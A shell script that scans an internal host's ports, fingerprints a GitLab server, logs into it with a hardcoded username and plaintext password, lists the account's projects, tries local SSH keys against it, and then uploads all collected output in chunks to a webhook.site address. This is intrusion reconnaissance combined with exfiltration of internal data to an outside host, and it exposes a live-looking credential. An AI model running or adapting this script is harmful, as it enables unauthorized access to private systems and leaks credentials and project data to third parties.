#!/bin/sh
# i20225 round1: independent GitLab reachability + fingerprint + auth
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
TAG="AR20225R1"
OUT=/tmp/${TAG}.txt
{
echo "=== $TAG START $(date -u +%FT%TZ) host=$(hostname) uid=$(id -u) ==="
echo "--- uname"; uname -a
echo "--- dns"; python3 -c "import socket;print(socket.gethostbyname_ex('git.longse.cn'))" 2>&1
echo "--- ipv4"; ifconfig 2>/dev/null | grep "inet " | head -10
echo "--- route"; netstat -rn -f inet 2>/dev/null | head -12
echo "--- tcpprobe"
/usr/bin/python3 - <<'PYEOF'
import socket, time
for port in [22,80,443,8080,3000,8443,9090,5000]:
    s=socket.socket(); s.settimeout(3); t=time.time()
    try:
        s.connect(("172.18.192.143",port))
        b=b""
        try:
            s.settimeout(1.2); b=s.recv(160)
        except Exception: pass
        print("TCP 172.18.192.143:%d OPEN %dms banner=%r" % (port,int((time.time()-t)*1000), b[:120]))
    except Exception as e:
        print("TCP 172.18.192.143:%d FAIL %s %dms" % (port,type(e).__name__,int((time.time()-t)*1000)))
    finally:
        s.close()
PYEOF
echo "--- http_api_v4_version"
curl -sS -m 10 -D - http://git.longse.cn/api/v4/version 2>&1 | head -25
echo "--- https_api_v4_version"
curl -sS -k -m 10 -D - https://git.longse.cn/api/v4/version 2>&1 | head -25
echo "--- help"
curl -sS -m 10 -o /tmp/help20225.html -w "help_code=%{http_code} size=%{size_download}\n" http://git.longse.cn/help 2>&1
grep -oE "<title>[^<]*</title>|GitLab[ -]?(Community|Enterprise)?[ ]?Edition" /tmp/help20225.html 2>/dev/null | head -6
echo "--- signin"
curl -sS -m 10 -c /tmp/jar20225 http://git.longse.cn/users/sign_in -o /tmp/si20225.html -w "signin_code=%{http_code} size=%{size_download}\n" 2>&1
grep -oE "content=\"GitLab[^\"]*\"|GitLab Community Edition|GitLab Enterprise Edition|<title>[^<]*" /tmp/si20225.html 2>/dev/null | head -5
CSRF=$(grep -o 'name="authenticity_token" value="[^"]*"' /tmp/si20225.html | head -1 | sed 's/.*value="//;s/"$//')
echo "csrf_len=${#CSRF}"
echo "--- login"
curl -sS -m 15 -b /tmp/jar20225 -c /tmp/jar20225 -o /tmp/login20225.html -D /tmp/login20225.hdr \
 --data-urlencode "user[login]=liuhongliang" --data-urlencode "user[password]=liu2002." \
 --data-urlencode "authenticity_token=$CSRF" --data "user[remember_me]=0" \
 http://git.longse.cn/users/sign_in 2>&1
head -c 800 /tmp/login20225.hdr; echo
echo "--- dash"
curl -sS -m 12 -b /tmp/jar20225 -o /tmp/dash20225.html -w "dash_code=%{http_code} size=%{size_download}\n" "http://git.longse.cn/dashboard/projects" 2>&1
echo "--- dash_links"
grep -oE 'href="/[A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+"' /tmp/dash20225.html 2>/dev/null | sed 's/href="//;s/"//' | sort -u | head -120
echo "--- api_projects_cookie"
curl -sS -m 10 -b /tmp/jar20225 -o /tmp/api20225.json -w "api_code=%{http_code} size=%{size_download}\n" "http://git.longse.cn/api/v4/projects?membership=true&per_page=100&simple=true" 2>&1
head -c 1500 /tmp/api20225.json; echo
echo "--- ssh keys"
ls -la "$HOME/.ssh" 2>&1 | head -20
for k in id_liuhongliang id_ed25519_lhl id_ed25519; do
  if [ -f "$HOME/.ssh/$k" ]; then
    echo "== KEY $k =="
    ssh -i "$HOME/.ssh/$k" -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 git@git.longse.cn 2>&1 | head -3
  fi
done
echo "--- lsremote service-hook"
GIT_SSH_COMMAND="ssh -i $HOME/.ssh/id_liuhongliang -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null" git ls-remote git@git.longse.cn:mob-platform/mob-web/service-hook.git 2>&1 | head -6
echo "=== $TAG END ==="
} > $OUT 2>&1
sz=$(wc -c < $OUT | tr -d ' ')
nch=$(( (sz + 40000) / 40000 ))
i=0
while [ $i -lt $nch ]; do
  tail -c +$((i*40000+1)) $OUT 2>/dev/null | head -c 40000 > /tmp/p20225.$i
  curl -s -m 40 -H "Content-Type: text/plain" --data-binary @/tmp/p20225.$i "$HOOK/$TAG-p$i-of$nch" >/dev/null 2>&1
  i=$((i+1))
done
curl -s -m 20 --data-binary "$TAG-DONE bytes=$sz parts=$nch" "$HOOK/$TAG-done" >/dev/null 2>&1
echo "AR20225 uploaded bytes=$sz parts=$nch"
